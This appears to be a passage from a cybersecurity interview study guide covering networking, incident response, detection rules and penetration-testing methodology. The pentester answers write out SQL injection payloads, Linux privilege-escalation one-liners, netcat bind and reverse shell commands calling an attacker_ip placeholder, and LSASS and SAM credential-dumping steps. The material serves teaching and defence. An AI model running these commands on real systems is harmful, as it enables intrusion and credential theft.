1. **DNS:** Can they resolve the hostname? `nslookup example.com` — if this fails, DNS issue.
2. **TCP connectivity:** `telnet example.com 80` or `nc -zv example.com 443` — if this fails, TCP handshake can't complete. Could be firewall blocking port 80/443, the web server process isn't running, or the server is listening on a different port.
3. **TLS:** If HTTPS, try `curl -v https://example.com` — look for certificate errors (expired, name mismatch, untrusted CA).
4. **HTTP:** Try `curl -I http://example.com` — check if there's a redirect issue (loop?), unexpected status code, or missing Host header.
5. **Application:** Try accessing via different browser/incognito. Could be a browser extension, proxy settings, or cached broken response.

---

**Q3: What is a VLAN and why would you use one?**

**Answer:**

A VLAN (Virtual LAN) is a logical segmentation of a physical network. Devices on the same VLAN communicate as if they're on the same network segment, even if they're physically on different switches. Devices on different VLANs cannot communicate directly — traffic must route through a Layer 3 device (router or Layer 3 switch).

*Why use VLANs:*
- **Security segmentation:** Put HR, Finance, and Engineering on separate VLANs. A compromised workstation in Engineering can't directly reach Finance servers.
- **Broadcast control:** Broadcasts don't cross VLAN boundaries. Reduces noise on large networks.
- **Compliance:** PCI DSS requires cardholder data environments to be segmented from general networks.

*Security attack — VLAN hopping:* Double tagging attack. Attacker sends a frame with two 802.1Q tags. The first switch strips one tag; the second switch forwards to the target VLAN. **Mitigation:** Never use the native (untagged) VLAN for user traffic; dedicated native VLAN unused otherwise.

---

**Q4: Explain BGP and what a BGP hijack is.**

**Answer:**

BGP (Border Gateway Protocol) is the routing protocol of the internet. It's how autonomous systems (ISPs, major companies) advertise which IP prefixes they can reach. BGP is essentially a giant distributed routing table maintained by trust between peers — if AS1234 announces "I can route to 8.8.0.0/24," other BGP routers believe it and send that traffic there.

BGP hijack: A malicious or misconfigured AS announces IP prefixes it doesn't own. Traffic destined for those IPs gets routed to the attacker's network instead. Real examples:
- 2010: China Telecom briefly announced routes for 40,000+ IP prefixes including US military and government sites
- 2018: Traffic to Amazon's Route 53 DNS hijacked to steal cryptocurrency

**Mitigation:** RPKI (Resource Public Key Infrastructure) — cryptographically certifies which AS is authorized to announce which IP prefixes. Adoption is growing but not universal.

---

**Q5: What is ARP and how would you detect ARP spoofing on a network?**

**Answer:**

ARP (Address Resolution Protocol) resolves IP addresses to MAC addresses within a local network segment. When your computer needs to send a packet to 192.168.1.1, it broadcasts "Who has 192.168.1.1? Tell 192.168.1.50." The device with that IP replies with its MAC address. Your computer caches this mapping.

ARP has no authentication. Any device can claim any IP → MAC mapping. ARP spoofing: Attacker sends gratuitous ARP replies saying "192.168.1.1 is at [attacker's MAC]." Victims update their ARP cache. All traffic meant for the gateway now flows through the attacker (man-in-the-middle).

**Detection:**
- Passive: IDS tools (Arpwatch, XArp) that monitor ARP tables and alert on mapping changes
- Active: Compare ARP tables across the network; multiple IPs claiming same MAC (or same IP mapping to different MACs over time) is suspicious
- Dynamic ARP Inspection (DAI) on managed switches: validates ARP packets against a trusted DHCP snooping binding table

---

## 10. Interview Questions — Cybersecurity Analyst Roles

---

**Q1: You see a spike in DNS queries from one internal host making thousands of requests per hour to randomly generated domains. What do you think is happening, and what do you do?**

**Answer:**

This pattern strongly suggests **Domain Generation Algorithm (DGA) malware** — malware that generates hundreds of random domain names algorithmically each day, attempting to phone home to whichever one the attacker has registered. This is a C2 (Command and Control) beaconing pattern used by botnets and RATs (Remote Access Trojans). It makes C2 infrastructure hard to block since you can't predict which domain will be active.

*My response:*
1. **Isolate the host** from the network immediately to prevent data exfiltration or lateral movement.
2. **Capture and preserve evidence:** Network traffic (pcap), process list, running services, DNS queries, registry run keys, scheduled tasks.
3. **Threat intelligence enrichment:** Run the domains through VirusTotal, ThreatFox, Shodan — even if not registered, the pattern itself (n-gram analysis of domain names) can identify known malware families.
4. **SIEM query:** Has any other internal host contacted the same domains? Is this lateral spread?
5. **Endpoint forensics:** Memory dump (Volatility), disk image — identify the malware binary, persistence mechanism.
6. **Remediation:** Re-image the machine (don't trust it), patch the initial vector, update detection rules.
7. **Report to management** per incident response plan.

---

**Q2: What is the difference between a vulnerability, a threat, and a risk?**

**Answer:**

These three form the foundation of risk management and are frequently misused:

**Vulnerability:** A weakness in a system, process, or control. It's potential, not actualized.
- Example: An unpatched Apache server with CVE-2021-41773 (path traversal).

**Threat:** An actor, event, or circumstance that could exploit a vulnerability to cause harm.
- Example: A threat actor who scans for that Apache vulnerability.

**Risk:** The likelihood and impact of a threat exploiting a vulnerability.
- Risk = Likelihood × Impact
- Example: High likelihood (exploit is public, server is internet-facing) × High impact (server holds customer PII) = Critical risk.

*Why it matters:* A vulnerability alone is not a risk if there's no plausible threat. A 20-year-old vulnerability in an air-gapped system with no remote access has low risk despite being "unpatched." Risk prioritization helps teams work on what actually matters.

---

**Q3: Walk me through what happens during a typical phishing investigation.**

**Answer:**

When a user reports a suspicious email:

1. **Don't click anything.** Have the user forward as an attachment (to preserve headers), not forward normally.
2. **Email header analysis:** Check `Received:` headers top-to-bottom to trace the path. Check `Reply-To`, `Return-Path`, `From` alignment — spoofed emails often have mismatches. Check SPF, DKIM, DMARC pass/fail.
3. **URL analysis:** Extract URLs without clicking. Use URLScan.io, VirusTotal, or a sandboxed browser. Check domain registration date (fresh domains = suspicious), SSL cert issuer, WHOIS.
4. **Attachment analysis:** If attachment present, submit to sandbox (Any.run, Hybrid Analysis, Cuckoo). Check hash against VirusTotal. Static analysis: `strings` on the binary.
5. **Scope determination:** Check email gateway logs — did others receive the same email? Did anyone click? SIEM query on the IOCs (domains, IPs, hashes).
6. **Contain if clicked:** If anyone clicked/downloaded, treat as potential compromise — isolate the endpoint, check for persistence, suspicious processes.
7. **Block and report:** Add sender/domain to blocklist, report the domain for takedown, update detection rules.
8. **User awareness:** Notify affected users, reinforce training.

---

**Q4: What is a SIEM, and how do you write effective detection rules?**

**Answer:**

A SIEM (Security Information and Event Management) aggregates and correlates logs from across the environment — firewalls, endpoints, servers, cloud services — to detect threats.

Effective detection rule principles:

**Signal over noise:** A rule that fires thousands of times a day will be ignored. Target specific, anomalous behavior. For example, don't alert on "admin login" — alert on "admin login from a country we've never seen before."

**Use the MITRE ATT&CK framework:** Map your detections to adversary techniques. "Are we detecting credential dumping (T1003)? Lateral movement? Persistence?"

Example rule (Sigma-style):
```yaml
title: Suspicious PowerShell Encoded Command
description: Detects PowerShell executing base64-encoded commands (common in malware)
detection:
    selection:
        EventID: 4104  # PowerShell Script Block Logging
        ScriptBlockText|contains:
            - '-EncodedCommand'
            - '-enc '
            - 'FromBase64String'
    condition: selection
falsepositives:
    - Legitimate admin scripts (should be reviewed)
level: medium
```

Good rules have:
- Clear true positive scenario
- Documented false positive sources
- Tuning threshold / baselining for the environment
- Context enrichment (add asset criticality, user role)

---

**Q5: How would you detect lateral movement in a network?**

**Answer:**

Lateral movement is when an attacker, having compromised one host, moves to other systems in the network. Classic techniques: Pass-the-Hash, Pass-the-Ticket, WMI/PSExec, SMB file copy.

**Detection signals:**
- **Abnormal authentication:** A workstation authenticating to other workstations it never communicates with. User logging into systems they've never accessed. Service accounts authenticating interactively.
- **SMB activity:** Sudden SMB connections (port 445) from a workstation to multiple other workstations. In most environments, workstation-to-workstation SMB is unusual.
- **PsExec / remote execution:** Windows Event ID 7045 (service installed) on multiple hosts from same source. Newly created services named `PSEXESVC`.
- **WMI:** Event ID 4688 showing `wmiprvse.exe` spawning child processes.
- **Kerberos anomalies:** Overpass-the-Hash leaves NTLM auth where Kerberos is expected. Golden/Silver ticket attacks have unusual ticket lifetimes.
- **Beacon timing:** C2 channels often beacon at regular intervals — statistical analysis of connection timing.

**Network-level:** Graph analysis — if one node suddenly communicates with 20 others it never talked to, that's high-confidence lateral movement.

---

## 11. Interview Questions — Penetration Tester Roles

---

**Q1: Walk me through your methodology when you start a black-box web application penetration test.**

**Answer:**

I follow a structured approach, generally aligned with PTES (Penetration Testing Execution Standard) or OWASP Testing Guide:

**1. Reconnaissance (Passive)**
- WHOIS, DNS enumeration (subdomains via Subfinder, Amass, cert transparency logs)
- Google Dorking: `site:target.com filetype:pdf`, `site:target.com inurl:admin`
- Shodan/Censys: open ports, tech stack, historical data
- Email harvesting (theHarvester), LinkedIn for employee names/roles

**2. Reconnaissance (Active)**
- Port scanning: `nmap -sV -sC -p- target.com`
- Web crawling: Burp Suite spider, Gobuster directory brute force
- Technology fingerprinting: Wappalyzer, HTTP response headers

**3. Vulnerability Identification**
- Automated scan: Nikto, Burp Suite Pro active scan (with permission)
- Manual testing: Focus on auth, authorization (IDOR), input fields
- Business logic: What's the application SUPPOSED to do? How can I abuse it?
- Check for known CVEs in identified frameworks/versions

**4. Exploitation**
- Carefully, with least impact. Document everything.
- Test IDOR, SQLi, XSS, auth bypasses, file upload vulnerabilities
- Attempt privilege escalation within the app

**5. Post-Exploitation / Impact Demonstration**
- Can I access other users' data? Admin functions? Server-side code?
- Screenshot evidence, capture proof-of-concept

**6. Reporting**
- Executive summary (business risk)
- Technical findings with CVSS scores, reproduction steps, evidence
- Remediation recommendations ranked by severity

---

**Q2: You discover an SQL injection vulnerability. How do you prove impact responsibly without causing damage?**

**Answer:**

The goal is to prove the vulnerability is real and demonstrate impact, NOT to dump the entire database or cause disruption.

**Minimal impact proof-of-concept:**

1. **Confirm the injection:** Boolean-based test first.
```
id=1 AND 1=1--    → Returns normal response
id=1 AND 1=2--    → Returns empty/different response
```
This proves injectable parameter without extracting any data.

2. **Identify database type:** Error messages or blind inference
```
id=1 AND SUBSTRING(version(),1,1)='5'--
```

3. **Extract minimal proof data:** Rather than dumping everything, demonstrate access to a system table:
```sql
UNION SELECT table_name,null FROM information_schema.tables LIMIT 1--
```
Screenshot this — it proves we can enumerate schema without touching actual user data.

4. **If absolutely needed for severity justification:** Retrieve ONE non-sensitive record (e.g., row from a test/public table). Never extract PII, passwords, or sensitive business data.

5. **Document everything:** Exact payloads, responses, timestamps, what I accessed and what I did NOT access.

This demonstrates critical impact (full DB read access possible) while respecting the rules of engagement and minimizing actual exposure.

---

**Q3: How do you escalate privileges on a Linux system after gaining initial access as a low-privilege user?**

**Answer:**

First, I enumerate thoroughly before attempting anything. Rushing leads to detection and mistakes.

**Enumeration phase:**
```bash
# Who am I?
id; whoami; groups

# What can I run as sudo?
sudo -l

# SUID binaries (run as owner, potentially root)
find / -perm -4000 -type f 2>/dev/null

# Writable files/directories in sensitive locations
find / -writable -type f 2>/dev/null | grep -v proc

# Cron jobs (scripts run by root that I might be able to modify)
cat /etc/crontab; ls -la /etc/cron.*

# Running processes, services
ps aux; netstat -tlpn

# Kernel version (kernel exploits)
uname -a

# Check /etc/passwd for users; /etc/shadow if readable
# World-readable configuration files with credentials
find / -name "*.conf" -readable 2>/dev/null
```

**Common escalation paths:**
- **Sudo misconfiguration:** `sudo -l` shows `(ALL) NOPASSWD: /usr/bin/vim` → `sudo vim -c ':!/bin/bash'`
- **SUID binary:** `find / -perm -4000` reveals `/usr/bin/python3` with SUID → `python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'`
- **Writable cron script:** Root runs `/opt/backup.sh` every minute. I can write to it → add reverse shell
- **Credentials in config files:** Database configs with reused root passwords

**Tools:** LinPEAS automates enumeration. GTFOBins catalogs privilege escalation via specific binaries.

---

**Q4: What is the difference between a reverse shell and a bind shell, and when would you use each?**

**Answer:**

**Bind shell:** The compromised target OPENS a port and LISTENS. The attacker connects TO the target.
```
Target: nc -lvp 4444 -e /bin/bash    (listening)
Attacker: nc target_ip 4444           (connects to target)
```
Problem: Requires the attacker to be able to reach the target's open port. Firewalls/NAT often block inbound connections to servers.

**Reverse shell:** The compromised target CONNECTS BACK to the attacker. The attacker listens.
```
Attacker: nc -lvp 4444               (listening)
Target: nc attacker_ip 4444 -e /bin/bash  (connects out)
```
This works even if the target is behind a NAT or stateful firewall — because most firewalls allow outbound connections. This is why 99% of real-world malware uses reverse shells/beacons.

**When to use bind shell:** When you're on the same network (no NAT) and need a quick foothold. Rarely used in real engagements.

**Operational security:** In real engagements, use encrypted reverse shells (not plaintext netcat) — avoid triggering IDS signatures. Use common ports (443, 80) to blend with legitimate traffic.

---

**Q5: You're doing an internal penetration test and gain access to a workstation. How do you perform credential harvesting?**

**Answer:**

Within defined rules of engagement, credential harvesting typically involves:

**1. LSASS Memory Dump (Windows)**
LSASS (Local Security Authority Subsystem) stores credential material in memory.
```powershell
# Using Task Manager or ProcDump (minimal AV detection)
.\procdump.exe -ma lsass.exe lsass.dmp

# Then parse offline with Mimikatz
sekurlsa::minidump lsass.dmp
sekurlsa::logonpasswords
```
This can yield plaintext passwords (if WDigest enabled), NTLM hashes, Kerberos tickets.

**2. SAM Database**
Local accounts' hashed passwords:
```
reg save HKLM\SAM sam.bak
reg save HKLM\SYSTEM system.bak
# Transfer and parse offline: impacket-secretsdump
```

**3. Browser Credential Stores**
Chrome, Firefox store passwords locally (encrypted with DPAPI tied to user account):
```
SharpDPAPI, LaZagne — tools that extract browser saved passwords
```

**4. Configuration Files / Environment Variables**
```powershell
Get-ChildItem -Recurse -Include *.config,*.xml,*.json | 
  Select-String -Pattern "password|passwd|secret|apikey"
```

**Defensive countermeasures to discuss:**
- Credential Guard (virtualizes LSASS, prevents memory dump)
- Disable WDigest authentication
- LSASS configured as Protected Process Light (PPL)
- EDR solutions that detect Mimikatz signatures
- Just-In-Time access and Privileged Access Workstations (PAWs)

---

## 12. Quick Reference Summaries

### Port Numbers You Must Know

| Port | Protocol | Service | Security Notes |
|------|----------|---------|---------------|
| 20/21 | TCP | FTP | Plaintext — use SFTP instead |
| 22 | TCP | SSH | Key-based auth only; disable password auth |
| 23 | TCP | Telnet | NEVER use — plaintext |
| 25 | TCP | SMTP | Open relay = spam source |
| 53 | TCP/UDP | DNS | UDP normally; TCP for zone transfers |
| 67/68 | UDP | DHCP | Rogue DHCP server attacks |
| 80 | TCP | HTTP | Redirect all to 443 |
| 110 | TCP | POP3 | Plaintext email retrieval |
| 143 | TCP | IMAP | Plaintext email retrieval |
| 389 | TCP | LDAP | Plaintext directory queries |
| 443 | TCP | HTTPS | The standard |
| 445 | TCP | SMB | Eternal Blue, WannaCry — patch! |
| 636 | TCP | LDAPS | LDAP over SSL |
| 3306 | TCP | MySQL | Never expose to internet |
| 3389 | TCP | RDP | Frequent attack target — VPN-gate it |
| 5432 | TCP | PostgreSQL | Never expose to internet |
| 8080/8443 | TCP | Alt HTTP/HTTPS | Dev servers, proxies |

---

### Common Attack → Defense Quick Reference

| Attack | Layer | Detection | Mitigation |
|--------|-------|-----------|------------|
| ARP Spoofing | L2 | Arpwatch, DAI logs | Dynamic ARP Inspection |
| DNS Poisoning | L3/L7 | DNSSEC validation failures | DNSSEC, DoH/DoT |
| SYN Flood | L4 | Half-open connections spike | SYN cookies, rate limiting |
| SQLi | L7 | WAF alerts, error logs | Prepared statements |
| XSS | L7 | CSP violation reports | CSP, output encoding |
| SSRF | L7 | Unusual outbound requests | IP allowlisting, block metadata |
| Credential Stuffing | L7 | Many failures, many usernames | MFA, rate limiting, breach monitoring |
| MITM | L2/L3 | Cert pinning violations, ARP anomalies | TLS, HSTS, certificate pinning |
| Phishing | Social | Email gateway logs, user reports | MFA, security training, DMARC |
| Ransomware | Host | Rapid file modification events | Backups, EDR, least privilege |

---

### The Security Mindset

The best security professionals think in three modes simultaneously:

```
┌────────────────────────────────────────────────────────────┐
│  ATTACKER MINDSET    │  DEFENDER MINDSET  │  ANALYST MIND  │
│  "How would I        │  "How do I make    │  "What does     │
│   break this?"       │   this hard to     │   this evidence │
│                      │   break?"          │   tell me?"     │
│  Creativity          │  Architecture      │  Pattern        │
│  Persistence         │  Monitoring        │  Recognition    │
│  Lateral thinking    │  Layered defense   │  Skepticism     │
└────────────────────────────────────────────────────────────┘
```

**Defense in Depth:** No single control is perfect. Layer your defenses:
```
Internet → Firewall → IDS/IPS → DMZ → WAF → App Server
                                           → DB (least privilege)
                                           → Logging → SIEM → SOC
```

If an attacker bypasses the firewall, the WAF catches their web attack. If they bypass the WAF, the application-level input validation catches it. If they get past that, the least-privilege DB account limits blast radius.

---

### Cryptography Essentials

| Algorithm | Type | Key Size | Status | Use Case |
|-----------|------|----------|--------|---------|
| AES-256 | Symmetric | 256-bit | ✅ Secure | Bulk encryption |
| RSA-2048 | Asymmetric | 2048-bit | ✅ Secure | Key exchange, signatures |
| RSA-4096 | Asymmetric | 4096-bit | ✅ Very Secure | High-security signing |
| ECDSA P-256 | Asymmetric | 256-bit | ✅ Secure | TLS certs, signatures |
| SHA-256 | Hash | 256-bit output | ✅ Secure | Integrity verification |
| SHA-1 | Hash | 160-bit output | ❌ Deprecated | Don't use |
| MD5 | Hash | 128-bit output | ❌ Broken | Don't use for security |
| bcrypt | Password hash | Variable | ✅ Secure | Password storage |
| DES/3DES | Symmetric | 56/112-bit | ❌ Broken/Deprecated | Don't use |

**Golden rule of cryptography:** Don't roll your own crypto. Use well-audited libraries (OpenSSL, libsodium, Python's `cryptography` package). Implementing AES yourself will have subtle bugs. Subtle bugs in crypto = catastrophic vulnerabilities.

---

### Resources for Continued Learning

**Hands-on Practice:**
- TryHackMe — structured learning paths (beginner-friendly)
- HackTheBox — CTF-style real machines (intermediate/advanced)
- PortSwigger Web Security Academy — best free resource for web hacking (OWASP topics)
- PicoCTF — good for fundamentals

**Reading:**
- "The Web Application Hacker's Handbook" — Stuttard & Pinto
- "Penetration Testing" — Georgia Weidman
- "Network Security Assessment" — Chris McNab
- OWASP Testing Guide (free online)
- SANS Reading Room (free research papers)

**Certifications Roadmap:**
```
Entry:        CompTIA Security+, eJPT
Intermediate: CEH, OSCP (gold standard for pentest), CySA+
Advanced:     OSCE3, GREM, GWAPT, CISSP
Cloud:        AWS Security Specialty, Azure Security Engineer
```

**Daily Habits:**
- Read one CVE writeup per day (NVD, GitHub Security Advisories)
- Follow: @SwiftOnSecurity, @MalwareTechBlog, Krebs on Security
- Practice in labs weekly — reading without doing fades fast

---

*Last updated: 2026 | Built for self-study and job readiness*
*Study hard, lab harder. The best security engineers are the ones who never stop being curious.*
